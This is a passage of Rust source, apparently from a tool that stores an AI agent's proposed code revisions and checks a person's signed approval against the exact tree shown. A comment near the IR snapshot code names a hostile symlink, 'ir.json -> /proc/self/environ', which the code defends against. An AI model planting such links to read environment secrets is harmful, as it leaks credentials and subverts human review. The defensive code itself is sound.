        if live.tree_hash == session.baseline_hash {
            return Err(ReviewError::conflict(json!({
                "reason": "empty_diff",
                "error": "working tree diff is empty",
            })));
        }
        if !args
            .evidence_node_ids
            .iter()
            .any(|id| !id.trim().is_empty())
        {
            return Err(ReviewError::conflict(json!({
                "reason": "empty_evidence",
                "error": "evidence_node_ids is empty",
            })));
        }
        let failing = current_failing_tests(ir, &session.state.project_id, &live.tree_hash);
        if !failing.is_empty() {
            return Err(ReviewError::conflict(json!({
                "reason": "failing_tests",
                "error": "a test on the current revision failed",
                "tests": failing,
            })));
        }
        Ok(())
    }
}

fn not_proposed(current_rev: u32, status: ProjectionStatus) -> ReviewError {
    ReviewError::conflict(json!({
        "reason": "not_proposed",
        "current_rev": current_rev,
        "status": status.as_str(),
    }))
}

fn clean_note(note: Option<&str>) -> Option<String> {
    note.map(str::trim)
        .filter(|s| !s.is_empty())
        .map(str::to_string)
}

fn history_status(history: &[RevisionBrief], rev: u32) -> ProjectionStatus {
    history
        .iter()
        .find(|h| h.rev == rev)
        .map(|h| h.status)
        .unwrap_or(ProjectionStatus::Proposed)
}

fn set_history(
    history: &mut [RevisionBrief],
    rev: u32,
    status: ProjectionStatus,
    note: Option<String>,
) {
    if let Some(h) = history.iter_mut().find(|h| h.rev == rev) {
        h.status = status;
        if note.is_some() {
            h.note = note;
        }
    }
}

fn etag(rev: u32, status: ProjectionStatus, tree_hash: &str) -> String {
    format!("{rev}:{}:{tree_hash}", status.as_str())
}

/// A view's etag also covers the fingerprint computed from the bytes it shows, so any
/// change to those bytes (or to whether they match the recorded one) is a fresh view.
fn view_etag(
    rev: u32,
    status: ProjectionStatus,
    tree_hash: &str,
    tree_sha256: &str,
    tampered: bool,
) -> String {
    let base = etag(rev, status, tree_hash);
    match (tree_sha256.is_empty(), tampered) {
        (true, false) => base,
        (_, true) => format!("{base}:{tree_sha256}:tampered"),
        (false, false) => format!("{base}:{tree_sha256}"),
    }
}

/// The canonical IR artifacts MCP `project` writes at the top of `review/`.
const IR_ARTIFACTS: [&str; 2] = ["ir.json", "DIFF.ir.patch"];

/// Keep a copy of the current IR artifacts with the revision they were projected for.
fn snapshot_ir_artifacts(review_root: &Path, rev_dir: &Path) -> ReviewResult<()> {
    for name in IR_ARTIFACTS {
        // Read with no symlink followed (#782): the agent can write `review/`, and a link
        // there (`ir.json -> /proc/self/environ`) must not be copied into a revision.
        if let Some(bytes) = beneath::read(beneath::Base::plain(review_root), name) {
            fs::write(rev_dir.join(name), bytes)?;
        }
    }
    Ok(())
}

/// After a delete, the top-level IR artifacts describe the revision that is now latest:
/// its snapshot when it has one, otherwise nothing (never the deleted revision's graph).
fn restore_ir_artifacts(review_root: &Path, session_dir: &Path, latest: u32) -> ReviewResult<()> {
    for name in IR_ARTIFACTS {
        let dst = review_root.join(name);
        let snapshot = (latest > 0)
            .then(|| store_read(session_dir, &format!("revs/rev-{latest}"), name))
            .flatten();
        match snapshot {
            Some(bytes) => {
                // Replace whatever is there (a symlink included) rather than write
                // through it.
                let _ = fs::remove_file(&dst);
                fs::write(&dst, bytes)?;
            }
            None => {
                if dst.is_file() {
                    fs::remove_file(&dst)?;
                }
            }
        }
    }
    Ok(())
}

/// The person's signed approval of a revision, kept verbatim next to `rev.json` (#782).
const APPROVAL_FILE: &str = "approval.json";

/// The stored approval of revision `n`, or `null`. Only its signature makes it count.
fn read_approval(session_dir: &Path, n: u32) -> Value {
    fs::read_to_string(rev_dir(session_dir, n).join(APPROVAL_FILE))
        .ok()
        .and_then(|raw| serde_json::from_str(&raw).ok())
        .unwrap_or(Value::Null)
}

/// The old side of every path in `snapshot` (`files` and `deleted`), read from commit
/// `base_sha` of the repository at `root` and verified (#978): `{path, mode, content_base64,
/// sha256}`, or `{path, absent: true}` where the base has no file. With the base commit's
/// subject.
fn export_base_files(
    root: &Path,
    base_sha: &str,
    snapshot: &Value,
) -> ReviewResult<(Vec<Value>, String)> {
    if base_sha.is_empty() {
        return Err(ReviewError::conflict(json!({
            "reason": "no_base_commit",
            "error": "the project has no base commit, so there is nothing a patch could apply onto",
        })));
    }
    let paths = snapshot_paths(snapshot);
    let read = crate::git_base::read_base_files(root, base_sha, paths.iter()).ok_or_else(|| {
        ReviewError::conflict(json!({
            "reason": "base_unverified",
            "error": "the base commit's files could not be read from git and verified, so no patch can be made against it",
        }))
    })?;
    Ok((base_side(&paths, &read.files), read.subject))
}

/// Every path of an export snapshot: its `files`, then its `deleted`.
fn snapshot_paths(snapshot: &Value) -> Vec<String> {
    let mut paths: Vec<String> = snapshot["files"]
        .as_array()
        .into_iter()
        .flatten()
        .filter_map(|f| f["path"].as_str().map(str::to_string))
        .collect();
    paths.extend(
        snapshot["deleted"]
            .as_array()
            .into_iter()
            .flatten()
            .filter_map(|d| d.as_str().map(str::to_string)),
    );
    paths
}

/// Export's `base_files`: each of `paths` with its old mode and bytes, or `absent`.
fn base_side(paths: &[String], read: &HashMap<String, BaseFile>) -> Vec<Value> {
    paths
        .iter()
        .map(|path| match read.get(path) {
            Some(Some((mode, bytes))) => json!({
                "path": path,
                "mode": mode,
                "encoding": "base64",
                "content_base64": base64_encode(bytes),
                "sha256": sha256_hex(bytes),
            }),
            _ => json!({ "path": path, "absent": true }),
        })
        .collect()
}

/// `human_sig::approval_tree_hash` of the change set `export_files` sends for tree `t`:
/// the base commit, each path changed from the baseline with its mode and the SHA-256 of
/// its bytes (or a deletion), and the safe symlinks export adds. `None` when a file
/// cannot be read.
fn change_set_hash(session: &Session, t: TreeRef, live: &Manifest) -> Option<String> {
    let manifest = manifest_of(session, t, live);
    let paths = changed_paths(&session.baseline, manifest);
    let bytes = read_tree_bytes(session, t, manifest, &paths);
    fingerprint_of(session, manifest, &bytes, &link_changes(session, t))
}

/// The bytes of tree `t` at `paths`, each read once: the single copy a view both diffs
/// and fingerprints (#782). A path not in `t` (deleted) or unreadable has no entry.
fn read_tree_bytes<'a>(
    session: &Session,
    t: TreeRef,
    manifest: &Manifest,
    paths: impl IntoIterator<Item = &'a String>,
) -> BTreeMap<String, Vec<u8>> {
    paths
        .into_iter()
        .filter(|p| manifest.contains_key(*p))
        .filter_map(|p| read_tree_file(session, t, p).map(|b| (p.clone(), b)))
        .collect()
}

fn git_mode(entry: &FileEntry) -> &'static str {
    if entry.exec {
        "100755"
    } else {
        "100644"
    }
}

/// `human_sig::approval_tree_hash` of tree `manifest` from bytes already read and the
/// link changes export adds (`links`, from [`link_changes`]). `None` when a changed
/// file's bytes are missing.
fn fingerprint_of(
    session: &Session,
    manifest: &Manifest,
    bytes: &BTreeMap<String, Vec<u8>>,
    links: &[ExportLink],
) -> Option<String> {
    use crate::human_sig::ChangeEntry;
    let mut entries = Vec::new();
    let held = link_paths(session, manifest, links);
    for path in changed_paths(&session.baseline, manifest) {
        if held.contains(&path) {
            continue;
        }
        let file = match manifest.get(&path) {
            Some(entry) => Some((git_mode(entry).to_string(), sha256_hex(bytes.get(&path)?))),
            None => None,
        };
        entries.push(ChangeEntry { path, file });
    }
    for link in exported_links(session, manifest, links) {
        entries.push(ChangeEntry {
            path: link.rel.clone(),
            file: link
                .target
                .as_ref()
                .map(|t| ("120000".to_string(), sha256_hex(t.as_bytes()))),
        });
    }
    crate::human_sig::approval_tree_hash(fingerprint_base(session), &entries).ok()
}

/// The links of the project: in a git project, the ones its last live scan found
/// (#1011); otherwise the safe links in the tree.
fn links_of(session: &Session) -> Vec<ExportLink> {
    session
        .links
        .clone()
        .unwrap_or_else(|| safe_symlinks(&session.state.root))
}

/// The base's links, by path, with their targets (#1035): the base commit's, read from
/// git, in a git project; the baseline scan's otherwise, or when the base commit's cannot
/// be read. `None` for a state recorded before the baseline's links were.
fn base_links(session: &Session) -> Option<BTreeMap<String, String>> {
    if session.state.git_head.is_some() {
        if let Some(rules) = session.rules() {
            return Some(rules.links.clone());
        }
    }
    session.state.baseline_links.clone()
}

/// The links a baseline records (#1035), by path, with their exact targets: the base
/// commit's mode-120000 entries when there is one (the working tree may already hold the
/// agent's changes), else the safe links in the tree.
fn baseline_link_map(root: &Path, head: Option<&str>) -> BTreeMap<String, String> {
    if let Some(head) = head {
        if let Some(rules) = crate::git_base::base_rules(root, head) {
            return rules
                .links
                .into_iter()
                .map(|(rel, target)| (rel, link_target_text(&target)))
                .collect();
        }
    }
    link_map(root)
}

/// The safe links in the tree below `root`, by path, with their targets.
fn link_map(root: &Path) -> BTreeMap<String, String> {
    safe_symlinks(root)
        .into_iter()
        .filter_map(|l| l.target.map(|t| (l.rel, t)))
        .collect()
}

/// The links the live tree changes from the base (#1035): one whose target differs, one
/// added (with its target) and one removed (with none). An unchanged link is none of
/// them. Without a record of the base's links, every link, as before.
fn live_link_changes(session: &Session) -> Vec<ExportLink> {
    let now = links_of(session);
    let Some(base) = base_links(session) else {
        return now;
    };
    let mut out: Vec<ExportLink> = now
        .iter()
        .filter(|l| base.get(&l.rel) != l.target.as_ref())
        .cloned()
        .collect();
    if session.links.is_none() {
        // The walk lists the links there now: a base link it does not find is gone.
        let listed: BTreeSet<&String> = now.iter().map(|l| &l.rel).collect();
        out.extend(
            base.keys()
                .filter(|rel| !listed.contains(rel))
                .map(|rel| ExportLink {
                    rel: rel.clone(),
                    target: None,
                }),
        );
        out.sort_by(|a, b| a.rel.cmp(&b.rel));
    }
    out
}

/// The link changes of tree `t` (#1035): a revision's frozen ones, the live tree's, and
/// none for the baseline.
fn link_changes(session: &Session, t: TreeRef) -> Vec<ExportLink> {
    match t {
        TreeRef::Baseline => Vec::new(),
        TreeRef::Rev(n) => session
            .revs
            .get(&n)
            .and_then(|r| r.links.clone())
            .unwrap_or_else(|| live_link_changes(session)),
        TreeRef::Live => live_link_changes(session),
    }
}

/// The live tree's hash: the files' [`tree_hash`], with the digest of the link changes
/// folded in when there are any (#1035).
fn live_tree_hash(manifest: &Manifest, link_digest: Option<&str>) -> String {
    match link_digest {
        Some(digest) => sha256_hex(format!("{}\0links\0{digest}", tree_hash(manifest)).as_bytes()),
        None => tree_hash(manifest),
    }
}

/// A revision's tree hash from what it froze: its manifest, and the digest of its link
/// changes when it has any, as [`live_tree_hash`] took it from the live tree (#1035).
fn rev_tree_hash(rec: &RevisionRecord) -> String {
    let digest = rec
        .links
        .as_deref()
        .filter(|l| !l.is_empty())
        .map(link_set_digest);
    live_tree_hash(&rec.manifest, digest.as_deref())
}

/// [`rev_tree_hash`] as it was before [`LINK_DIGEST_VERSION`] 1, when the link changes
/// were digested as `rel\0target` lines, which a path or target with a line break in it
/// made ambiguous. Only to recognize a stored hash for its upgrade.
fn rev_tree_hash_v0(rec: &RevisionRecord) -> Option<String> {
    let links = rec.links.as_deref().filter(|l| !l.is_empty())?;
    let mut sorted: Vec<&ExportLink> = links.iter().collect();
    sorted.sort_by(|a, b| a.rel.cmp(&b.rel));
    let lines: Vec<String> = sorted
        .iter()
        .map(|l| format!("{}\0{}", l.rel, l.target.as_deref().unwrap_or("\0deleted")))
        .collect();
    let digest = sha256_hex(lines.join("\n").as_bytes());
    Some(live_tree_hash(&rec.manifest, Some(&digest)))
}

/// Revisions frozen before [`LINK_DIGEST_VERSION`] 1 get their tree hash with the
/// unambiguous link digest, each only when its stored hash is exactly the old one of
/// what it froze (#1035). One that is not stays as it is: it no longer matches the live
/// tree, so it is stale, never approved or exported on a guess.
fn upgrade_rev_link_digests(session: &mut Session) -> ReviewResult<()> {
    let dir = session.dir.clone();
    for (n, rec) in session.revs.iter_mut() {
        if rev_tree_hash_v0(rec).as_deref() == Some(rec.tree_hash.as_str()) {
            rec.tree_hash = rev_tree_hash(rec);
            write_json(&rev_dir(&dir, *n).join("rev.json"), &*rec)?;
        }
    }
    session.state.link_digest_version = LINK_DIGEST_VERSION;
    Ok(())
}

/// Without a git scan (no base commit), the digest of the links that differ from the
/// baseline's, as [`link_scan`] makes it; `None` when none does or the baseline's links
/// were not recorded.
fn walked_link_digest(session: &Session) -> Option<String> {
    session.state.baseline_links.as_ref()?;
    let changed = live_link_changes(session);
    (!changed.is_empty()).then(|| link_set_digest(&changed))
}

/// The links of `links` (a tree's link changes) export adds to tree `manifest`'s change
/// set: none where a file is. A link in the place of a base file is one (#1035): it
/// stands for that path's change, not the file's deletion ([`link_paths`]).
fn exported_links<'a>(
    session: &'a Session,
    manifest: &'a Manifest,
    links: &'a [ExportLink],
) -> impl Iterator<Item = &'a ExportLink> {
    links.iter().filter(|l| {
        !manifest.contains_key(&l.rel)
            && (l.target.is_some() || !session.baseline.contains_key(&l.rel))
    })
}

/// The paths a link now holds in tree `manifest`'s change set (#1035): a base file
/// replaced by a link is that link's change, never a deletion beside it.
fn link_paths(session: &Session, manifest: &Manifest, links: &[ExportLink]) -> BTreeSet<String> {
    exported_links(session, manifest, links)
        .filter(|l| l.target.is_some())
        .map(|l| l.rel.clone())
        .collect()
}

/// The symlinks the fingerprint and export carry, shown as files whose content is the
/// link target (as git stores them), mode `120000` (#782).
fn symlink_files(
    session: &Session,
    manifest: &Manifest,
    links: &[ExportLink],
    git_old: Option<&HashMap<String, BaseFile>>,
) -> Vec<DiffFile> {
    let base = git_old.is_none().then(|| base_links(session)).flatten();
    exported_links(session, manifest, links)
        .map(|link| {
            // The old side: the base commit's link read from git, or the baseline's.
            let old = match git_old {
                Some(g) => g.get(&link.rel).cloned().flatten(),
                None => base
                    .as_ref()
                    .and_then(|b| b.get(&link.rel))
                    .map(|t| ("120000".to_string(), t.clone().into_bytes())),
            };
            // Its file id (#1035), so the person can select it whole like any file: from
            // each side's mode and bytes, so a link and a file with the same bytes differ.
            let side = |mode: &str, bytes: &[u8]| {
                let mut buf = mode.as_bytes().to_vec();
                buf.push(0);
                buf.extend_from_slice(bytes);
                sha256_hex(&buf)
            };
            let old_side = old.as_ref().map(|(mode, bytes)| side(mode, bytes));
            let new_side = link.target.as_ref().map(|t| side("120000", t.as_bytes()));
            let id = diff_engine::file_id(
                &link.rel,
                old_side.as_deref().map(|h| (h, false)),
                new_side.as_deref().map(|h| (h, false)),
            );
            let Some(new) = link.target.as_ref().map(String::as_bytes) else {
                // The base commit's link is gone (#1011).
                let old = old.map(|(_, bytes)| bytes).unwrap_or_default();
                let mut f = diff_engine::diff_file(&link.rel, Some(&old), None)
                    .unwrap_or_else(|| diff_engine::mode_change(&link.rel, "120000"));
                f.mode = Some("120000".to_string());
                f.file_id = id;
                return f;
            };
            let mut f = match &old {
                Some((mode, bytes)) if mode == "120000" && bytes.as_slice() == new => {
                    diff_engine::unchanged(&link.rel, diff_engine::FileChangeKind::Modified)
                }
                Some((_, bytes)) => diff_engine::diff_file(&link.rel, Some(bytes), Some(new))
                    .unwrap_or_else(|| diff_engine::mode_change(&link.rel, "120000")),
                None => diff_engine::diff_file(&link.rel, None, Some(new))
                    .unwrap_or_else(|| diff_engine::mode_change(&link.rel, "120000")),
            };
            f.mode = Some("120000".to_string());
            let same =
                matches!(&old, Some((mode, bytes)) if mode == "120000" && bytes.as_slice() == new);
            if !same {
                f.file_id = id;
            }
            f
        })
        .collect()
}

/// Revision `n`'s fingerprint, computed from its frozen tree; `None` when it cannot be
/// computed or differs from the one recorded when it was frozen (the tree changed).
fn frozen_fingerprint(session: &Session, n: u32) -> Option<String> {
    let rec = session.revs.get(&n)?;
    let now = change_set_hash(session, TreeRef::Rev(n), &Manifest::new())?;
    match &rec.tree_sha256 {
        Some(recorded) if *recorded != now => None,
        _ => Some(now),
    }
}

/// The signed approval must name this project and the fingerprint of tree `t` as it is
/// now (and, for a stored revision, as it was frozen): what the person saw is what gets
/// approved.
fn check_signed_tree(
    session: &Session,
    approval: &Value,
    t: TreeRef,
    live: &Manifest,
) -> ReviewResult<()> {
    let body: Value = approval["body"]
        .as_str()
        .and_then(|b| serde_json::from_str(b).ok())
        .unwrap_or(Value::Null);
    let project_id = session.state.project_id.as_str();
    let (Some(named), Some(signed)) = (
        body["project_id"].as_str(),
        body["tree_sha256"].as_str().filter(|s| !s.is_empty()),
    ) else {
        return Err(ReviewError::bad_request(
            "project_id and tree_sha256 are required: the app signs the project and the fingerprint of the tree it shows",
        ));
    };
    if named != project_id {
        return Err(ReviewError::conflict(json!({
            "reason": "wrong_project",
            "error": format!("the approval names project {named}, not {project_id}"),
        })));
    }
    let now = change_set_hash(session, t, live);
    let frozen = match t {
        TreeRef::Rev(n) => session.revs.get(&n).and_then(|r| r.tree_sha256.clone()),
        _ => None,
    };
    let moved = frozen.is_some() && frozen != now;
    if now.as_deref() != Some(signed) || moved {
        return Err(ReviewError::conflict(json!({
            "reason": "tree_changed",
            "error": "the tree is not the one shown when you approved; review it again",
            "tree_sha256": now,
            "frozen_tree_sha256": frozen,
            "signed_tree_sha256": signed,
        })));
    }
    Ok(())
}

/// Writes the revision `rec` describes into `stage`, where its tree was copied and where
/// `session.staged` points reads of it: stats and DIFF.patch from the frozen bytes, the
/// fingerprint, `memory_ops.json`, `rev.json` and the IR snapshot (#825).
fn write_staged_revision(
    session: &Session,
    stage: &Path,
    review_root: &Path,
    mut rec: RevisionRecord,
) -> ReviewResult<RevisionRecord> {
    let n = TreeRef::Rev(rec.rev);
    let manifest = rec.manifest.clone();
    let files = diff_trees(session, None, TreeRef::Baseline, n, &manifest, None, None);
    rec.stats = DiffStats::of(&files);
    let (patch, _) = patch_trees(session, TreeRef::Baseline, n, &manifest);
    fs::write(stage.join("DIFF.patch"), patch)?;
    rec.tree_sha256 = change_set_hash(session, n, &manifest);
    if !rec.memory_ops.is_empty() {
        write_json(&stage.join("memory_ops.json"), &rec.memory_ops)?;
    }
    write_json(&stage.join("rev.json"), &rec)?;
    snapshot_ir_artifacts(review_root, stage)?;
    Ok(rec)
}

fn rev_dir(session_dir: &Path, n: u32) -> PathBuf {
    session_dir.join("revs").join(format!("rev-{n}"))
}

/// Directory names under `revs/` that hold a `rev.json` (whether or not this build can
/// parse it), not an in-memory counter.
/// The pid in a stage directory's name (#825): `.rev-<N>.tmp-<pid>` is a revision
/// `propose` is building, `.rev-<N>.del-<pid>` one `delete_last_revision` moved aside;
/// either may end in `-<k>` when the plain name could not be cleared.
fn stage_pid(name: &str) -> Option<&str> {
    let digits = |s: &str| !s.is_empty() && s.bytes().all(|b| b.is_ascii_digit());
    let rest = name.strip_prefix(".rev-")?;
    let (n, tail) = rest
        .split_once(".tmp-")
        .or_else(|| rest.split_once(".del-"))?;
    let (pid, k) = tail
        .split_once('-')
        .map_or((tail, None), |(p, k)| (p, Some(k)));
    (digits(n) && digits(pid) && k.is_none_or(digits)).then_some(pid)
}

fn is_stage_name(name: &str) -> bool {
    stage_pid(name).is_some()
}

/// Whether the stage `name` belongs to a live process other than this one that runs
/// this same program: a second control process may be writing it (#825). A pid that an
/// unrelated process took over since (pid 1, a shell) does not keep the stage.
fn stage_of_another_live_process(name: &str) -> bool {
    stage_pid(name)
        .and_then(|p| p.parse::<u32>().ok())
        .is_some_and(|pid| {
            pid != std::process::id()
                && Path::new(&format!("/proc/{pid}")).exists()
                && runs_this_program(&pid.to_string())
        })
}

/// Whether process `pid` runs the same program as this one (#825): the same
/// `/proc/<pid>/exe` (a binary replaced on disk since reads ` (deleted)` after its
/// path), or, when either link cannot be read, the same `/proc/<pid>/comm`. When
/// neither can be read the process counts as this program, so its stage is kept.
fn runs_this_program(pid: &str) -> bool {
    let exe = |p: &str| {
        let link = fs::read_link(format!("/proc/{p}/exe")).ok()?;
        let link = link.to_str()?.to_string();
        Some(
            link.strip_suffix(" (deleted)")
                .map(str::to_string)
                .unwrap_or(link),
        )
    };
    if let (Some(own), Some(other)) = (exe("self"), exe(pid)) {
        return own == other;
    }
    let comm = |p: &str| fs::read(format!("/proc/{p}/comm")).ok();
    match (comm("self"), comm(pid)) {
        (Some(own), Some(other)) => own == other,
        _ => true,
    }
}

/// What [`sweep_stale_stages`] did: stages removed, stages that could not be (each
/// logged), stages left to a live process, and tombstones kept because they hold a
/// revision `state.json` still names.
#[derive(Debug, Default, PartialEq, Eq)]
struct Swept {
    removed: usize,
    failed: usize,
    live: usize,
    held: usize,
}

/// The revision number of a `.rev-<N>.del-<pid>` tombstone; `None` for a propose
/// stage (`.tmp-`) or any other name.
fn tombstone_rev(name: &str) -> Option<u32> {
    let (n, _) = name.strip_prefix(".rev-")?.split_once(".del-")?;
    is_stage_name(name).then(|| n.parse().ok()).flatten()
}

/// Removes the stage directories a crashed propose or delete left in `revs/` (#825).
/// They are never revisions, only a small disk leak, so nothing here fails: an entry
/// that cannot be removed is logged, counted and left. A `revs` that is not a directory
/// (a symlink too) is left alone, a stage that is a link is removed as the link, and a
/// stage of another live process is skipped.
///
/// A delete tombstone (`.rev-N.del-<pid>`) holding a `rev.json` is kept while `named(N)`
/// (`state.json` still names revision N) and `rev-N` holds no `rev.json`: a delete whose
/// rollback failed left the revision only there, and sweeping it would lose a revision
/// the state still names (#825).
fn sweep_stale_stages(session_dir: &Path, named: impl Fn(u32) -> bool) -> Swept {
    let mut swept = Swept::default();
    let revs = session_dir.join("revs");
    if !fs::symlink_metadata(&revs).is_ok_and(|m| m.is_dir()) {
        return swept;
    }
    let failed = |swept: &mut Swept, what: &Path, e: std::io::Error| {
        tracing::warn!("review store: cannot sweep {}: {e}", what.display());
        swept.failed += 1;
    };
    let entries = match fs::read_dir(&revs) {
        Ok(entries) => entries,
        Err(e) => {
            failed(&mut swept, &revs, e);
            return swept;
        }
    };
    for entry in entries {
        let entry = match entry {
            Ok(entry) => entry,
            Err(e) => {
                failed(&mut swept, &revs, e);
                continue;
            }
        };
        let name = entry.file_name();
        let Some(name) = name.to_str().filter(|n| is_stage_name(n)) else {
            continue;
        };
        if stage_of_another_live_process(name) {
            swept.live += 1;
            continue;
        }
        if let Some(n) = tombstone_rev(name).filter(|&n| named(n)) {
            if entry.path().join("rev.json").is_file()
                && !rev_dir(session_dir, n).join("rev.json").is_file()
            {
                tracing::error!(
                    "review store: {} holds revision {n}, which state.json still names; kept",
                    entry.path().display()
                );
                swept.held += 1;
                continue;
            }
        }
        match remove_entry(&entry.path()) {
            Ok(()) => swept.removed += 1,
            Err(e) => failed(&mut swept, &entry.path(), e),
        }
    }
    swept
}

/// Removes `path`: a directory with all it holds, anything else (a symlink too) itself.
fn remove_entry(path: &Path) -> std::io::Result<()> {
    if fs::symlink_metadata(path)?.is_dir() {
        fs::remove_dir_all(path)
    } else {
        fs::remove_file(path)
    }
}

/// A stage path for revision `n` in `revs` that is free: `.rev-<n>.<kind>-<pid>`,
/// removing what a crashed propose or delete of this pid left there, or with `-<k>`
/// after it when that cannot be removed (#825).
fn free_stage(revs: &Path, n: u32, kind: &str) -> ReviewResult<PathBuf> {
    let base = format!(".rev-{n}.{kind}-{}", std::process::id());
    for k in 0..64u32 {
        let stage = match k {
            0 => revs.join(&base),
            _ => revs.join(format!("{base}-{k}")),
        };
        if fs::symlink_metadata(&stage).is_err() {
            return Ok(stage);
        }
        match remove_entry(&stage) {
            Ok(()) => return Ok(stage),
            Err(e) => tracing::warn!("review store: cannot clear {}: {e}", stage.display()),
        }
    }
    Err(std::io::Error::other(format!(
        "no free stage name for {base} in {}",
        revs.display()
    ))
    .into())
}

/// Deletes the revision directory `dir` by moving it to `tomb`, running `check`, and
/// only then removing it; a failed check moves it back and is the error (#825). A
/// tombstone that cannot be removed is logged and left for the next sweep.
///
/// When the check fails and the revision cannot be moved back (something took
/// `rev-N` meanwhile, or `revs/` changed), it is moved to `rev-N.orphan-<secs>`, a name
/// no sweep removes, and the error names it as `orphaned_revision`. If even that fails
/// it stays as the tombstone, named as `stranded_revision`, which the sweep keeps while
/// `state.json` names the revision.
fn delete_aside(
    dir: &Path,
    tomb: &Path,
    check: impl FnOnce() -> ReviewResult<()>,
) -> ReviewResult<()> {
    fs::rename(dir, tomb)?;
    if let Err(mut e) = check() {
        if let Err(back) = fs::rename(tomb, dir) {
            let (key, kept) = match move_to_orphan(dir, tomb) {
                Ok(orphan) => ("orphaned_revision", orphan),
                Err(o) => {
                    tracing::error!(
                        "review store: cannot move {} back ({back}) or aside ({o})",
                        tomb.display()
                    );
                    ("stranded_revision", tomb.to_path_buf())
                }
            };
            tracing::error!(
                "review store: {} could not be moved back ({back}); it is at {}",
                dir.display(),
                kept.display()
            );
            if let Some(body) = e.body.as_object_mut() {
                let name = kept.file_name().map(|n| n.to_string_lossy().into_owned());
                body.insert(
                    key.to_string(),
                    json!(format!("revs/{}", name.unwrap_or_default())),
                );
            }
        }
        return Err(e);
    }
    if let Err(e) = fs::remove_dir_all(tomb) {
        tracing::warn!("review store: cannot remove {}: {e}", tomb.display());
    }
    Ok(())
}

/// Moves the tombstone `tomb` of revision directory `dir` to a free
/// `<dir>.orphan-<secs>[-k]` beside it (#825): not a stage name, so no sweep removes
/// it, and not `rev-N`, so it is no revision either.
fn move_to_orphan(dir: &Path, tomb: &Path) -> std::io::Result<PathBuf> {
    let secs = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map_or(0, |d| d.as_secs());
    let base = format!(
        "{}.orphan-{secs}",
        dir.file_name().unwrap_or_default().to_string_lossy()
    );
    let parent = dir.parent().unwrap_or(Path::new("."));
    for k in 0..64u32 {
        let orphan = match k {
            0 => parent.join(&base),
            _ => parent.join(format!("{base}-{k}")),
        };
        if fs::symlink_metadata(&orphan).is_ok() {
            continue;
        }
        return fs::rename(tomb, &orphan).map(|()| orphan);
    }
    Err(std::io::Error::other(format!(
        "no free orphan name for {base}"
    )))
}

fn stored_revision_numbers(session_dir: &Path) -> ReviewResult<Vec<u32>> {
    let revs = session_dir.join("revs");
    if !revs.is_dir() {
        return Ok(Vec::new());
    }
    let mut nums = Vec::new();
    for entry in fs::read_dir(&revs)? {
        let entry = entry?;
        if !entry.file_type()?.is_dir() {
            continue;
        }
        let file_name = entry.file_name();
        let Some(name) = file_name.to_str() else {
            continue;
        };
        let Some(rest) = name.strip_prefix("rev-") else {
            continue;
        };
        let Ok(n) = rest.parse::<u32>() else {
            continue;
        };
        // A revision directory holds its `rev.json` (#825): one without it was never
        // proposed. Stage directories (`.rev-N.tmp-<pid>`) do not match `rev-N` at all.
        if n > 0 && entry.path().join("rev.json").is_file() {
            nums.push(n);
        }
    }
    nums.sort_unstable();
    nums.dedup();
    Ok(nums)
}

fn apply_propose_args(rec: &mut RevisionRecord, args: &ProposeArgs) {
    let clean = |s: &Option<String>| {
        s.as_deref()
            .map(str::trim)
            .filter(|t| !t.is_empty())
            .map(str::to_string)
    };
    if let Some(s) = clean(&args.summary) {
        rec.summary = s;
    }
    if rec.summary.is_empty() {
        rec.summary = format!("{} files changed", rec.stats.files);
    }
    if let Some(r) = clean(&args.rationale) {
        rec.rationale = r;
    }
    if let Some(c) = clean(&args.confidence) {
        rec.confidence = Some(c);
    }
    if let Some(c) = clean(&args.confidence_note) {
        rec.confidence_note = Some(c);
    }
    if !args.evidence_node_ids.is_empty() {
        rec.evidence_node_ids = args.evidence_node_ids.clone();
    }
    if let Some(r) = args
        .resolution
        .as_ref()
        .filter(|r| *r != &Resolution::default())
    {
        rec.resolution = Some(r.clone());
    }
}

fn propose_summary(session: &Session, rec: &RevisionRecord, reused: bool) -> Value {
    json!({
        "project_id": session.state.project_id,
        "revision": rec.rev,
        "status": session.state.status.as_str(),
        "tree_hash": rec.tree_hash,
        "etag": view_etag(
            rec.rev,
            session.state.status,
            &rec.tree_hash,
            rec.tree_sha256.as_deref().unwrap_or(""),
            false,
        ),
        "stats": rec.stats,
        "summary": rec.summary,
        "reused": reused,
    })
}

fn manifest_of<'a>(session: &'a Session, t: TreeRef, live: &'a Manifest) -> &'a Manifest {
    match t {
        TreeRef::Baseline => &session.baseline,
        TreeRef::Rev(n) => &session.revs[&n].manifest,
        TreeRef::Live => live,
    }
}

#[cfg(test)]
thread_local! {
    /// Every `read_tree_file` on this thread, for tests that check a view reads each file
    /// it shows once (#782).
    static TREE_READS: std::cell::RefCell<Vec<(TreeRef, String)>> =
        const { std::cell::RefCell::new(Vec::new()) };
}

fn read_tree_file(session: &Session, t: TreeRef, rel: &str) -> Option<Vec<u8>> {
    #[cfg(test)]
    TREE_READS.with(|r| r.borrow_mut().push((t, rel.to_string())));
    match t {
        // No symlink is followed from the checked root or the store's `projects/` to the
        // file (#782): see `crate::beneath`.
        // The baseline copy, each read checked against its entry (#1015 round 9).
        TreeRef::Baseline => baseline_read(session, rel),
        TreeRef::Live => match session.index_files.get(rel) {
            Some(bytes) => Some(bytes.clone()),
            None => beneath::read(session.root_base(), rel),
        },
        TreeRef::Rev(n) => {
            let entry = session.revs.get(&n)?.manifest.get(rel)?;
            if session.baseline.get(rel) == Some(entry) {
                baseline_read(session, rel)
            } else if let Some((_, stage)) = session.staged.as_ref().filter(|(s, _)| *s == n) {
                store_read(&session.dir, stage, rel)
            } else {
                store_read(&session.dir, &format!("revs/rev-{n}/tree"), rel)
            }
        }
    }
}

/// `target_bytes`, when given, is the one copy of the target's bytes the caller also
/// fingerprints; the target is then not read again.
///
/// `git_old`, when given, is the old side: the base commit's files read from git and
/// verified (#782), used instead of the review store's baseline copy.
fn diff_trees(
    session: &Session,
    live: Option<&Manifest>,
    base: TreeRef,
    target: TreeRef,
    target_manifest: &Manifest,
    target_bytes: Option<&BTreeMap<String, Vec<u8>>>,
    git_old: Option<&HashMap<String, BaseFile>>,
) -> Vec<DiffFile> {
    let empty = Manifest::new();
    let base_manifest = manifest_of(session, base, live.unwrap_or(&empty));
    let mut files = Vec::new();
    for path in changed_paths(base_manifest, target_manifest) {
        let (old, base_mode) = match git_old {
            Some(git) => match git.get(&path).cloned().flatten() {
                Some((mode, bytes)) => (Some(bytes), Some(mode)),
                None => (None, None),
            },
            None => (
                base_manifest
                    .contains_key(&path)
                    .then(|| read_tree_file(session, base, &path))
                    .flatten(),
